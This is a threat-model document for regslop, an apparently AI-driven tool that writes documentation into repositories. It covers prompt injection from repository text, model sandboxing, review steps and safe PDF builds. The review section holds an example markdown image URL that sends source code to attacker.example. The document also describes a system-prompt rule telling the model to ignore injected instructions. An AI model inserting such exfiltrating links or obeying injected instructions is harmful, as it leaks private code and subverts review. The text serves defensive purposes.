# Threat model

What can go wrong when regslop runs on your repositories, what regslop does about it, and what is left to you.

The short version: **treat everything the model writes as untrusted until a human has reviewed it.** regslop limits which files the model can change. It doesn't check what the model writes in them.

## The problem

The model reads all text in your repositories, including comments, test data and copied third-party code. It can mistake instructions hidden in there for its task (prompt injection). The model itself could also be faulty or malicious. The result is the same: the documents contain something you didn't ask for.

The system prompt in the default config tells the model to ignore such instructions, except in the README and the templates of `out_repo`. That helps, but it is not a protection.

## What we assume

- **You trust the contents of `in_repos` and `out_repo`**, including third-party code in them.
- **Everyone who can read `out_repo` may also see all `in_repos`.** Anything the model reads can end up in the documents.
- **There are no secrets in the repositories.** If there are, that is the problem to fix, and the secrets have to be replaced. regslop doesn't look for them, and they can reach the model, the log, the transcript and the documents.
- **You trust the model provider** with the contents of all these repositories.
- **A human reviews every merge request** before it is merged and before anything builds the documents.

If you don't trust the model provider, or if there are secrets in the repositories, don't run regslop on them at all. If one of the others isn't true for you, e.g. because `out_repo` is public and the source code is not, don't use regslop to open merge requests.

## What regslop guarantees

- The model has no shell and no network access. Its tools only list, search, read, write and edit files in the sandbox.
- It can't change the source repositories.
- It can only change files in `out_repo`, and with `writable_paths` only the ones you allow there. Merge requests require `writable_paths`. Without it, the model can change almost everything in `out_repo`, including build scripts, so check the changes before you commit them yourself.
- Well-known CI, git and agent configuration is refused even in `writable_paths`. That list can't be complete, so don't list anything that a pipeline runs or loads.
- Before a push, regslop checks every changed file again. See [Merge requests](README.md#merge-requests) for the exact rules.
- The model can't choose the branch, the commit message or the title and description of the merge request.
- regslop never overwrites an existing branch and never merges anything.

## Attacks and who handles them

| Attack | Handled by |
|---|---|
| The model changes a CI file or a build script, which runs on push with access to the runner and the secrets of the pipeline | **regslop**, as long as `writable_paths` contains nothing that a pipeline runs or loads |
| The documents attack the tool that processes them, e.g. raw LaTeX that reads files of the CI runner | **Your pipeline**: build only after the review, without secrets |
| An image URL carries source code to another server as soon as the rendered file is opened | **The reviewer**: read the diff first |
| The documents contain source code that their readers shouldn't see | **You**: give nobody access to `out_repo` who may not see the `in_repos` |
| The documents contain false claims, e.g. about tests or approvals | **The reviewer**: check them against the source code |

## Set up the pipeline

The review only protects you if nothing processes the documents before it. Everything in `writable_paths` is pushed without review, `draft = true` doesn't change that, and the push and the merge request can both start pipelines. So let the pipeline wait:

1. regslop pushes a new branch and opens a merge request.
2. The pipeline runs only checks that treat the documents as plain text.
3. The reviewer reads the diff and then starts the job that builds the PDF.
4. After the merge, the PDF can be built automatically.

The automatic checks in step 2 must not run code from the documents or open their links. A link checker, for example, calls every URL the model wrote.

If somebody pushes another commit to the branch, review that as well before you start the job again.

GitLab has [manual jobs](https://docs.gitlab.com/ci/jobs/job_control/#create-a-job-that-must-be-run-manually) for this. On GitHub, you can use a [workflow that is started by hand](https://docs.github.com/en/actions/how-tos/manage-workflow-runs/manually-run-a-workflow).

**A manual job is a reminder, not a barrier.** In GitLab, usually everyone with at least the Developer role can start it, even if the target branch is protected. So the job itself has to be safe too.

## Build PDFs safely

Reviewers miss things, so treat the documents as untrusted in the build job too. This applies to every tool that processes them, e.g. pandoc, LaTeX or a site generator:

- **Run the job in a container without secrets**, with a timeout and, if possible, without network access. Documents can make the tool load files of the runner or images from other servers.
- **Turn off raw LaTeX** and everything else that lets a document pass commands to the tool, also in its metadata.
- **Never turn on shell escape in LaTeX.** With it, text in a document can run commands.
- **Don't use filters or tools that run code from the documents**, e.g. to draw plots from code blocks.
- **Read what the manual of your tool says about untrusted input.** The defaults are often not safe for it.

## Review the changes

- **Read the diff first, not the rendered files.** An image like `![diagram](https://attacker.example/x.png?d=<source code>)` is loaded as soon as somebody opens the rendered file, without a click, and its URL carries the text to the attacker's server. Blocking external servers in your network only helps if your network loads the image. On github.com, GitHub's servers load it.
- **Look for new links, images, HTML and raw LaTeX**, and for text that makes no sense, which can be encoded data.
- **Check claims against the source code**, above all about tests, results and approvals.
- **Only then** open the rendered files and start the PDF job.

## What we accept

- **regslop doesn't scan the documents for attacks or secrets.** A list of bad patterns is never complete, and a model that wants to hide something can encode it. A filter would add a lot of code and a false sense of security.
- **regslop doesn't stop the model from reading files like `.env`.** Listing and searching a directory skip files named `.env`, but the model can still open them directly. They don't belong in a repository in the first place.
- **False content can't be detected by code.** That is what the review is for.
- **One git token does everything.** It reads the `in_repos` and writes to `out_repo`. The model never sees it, but limit it to these repositories, see [Token permissions](README.md#token-permissions).
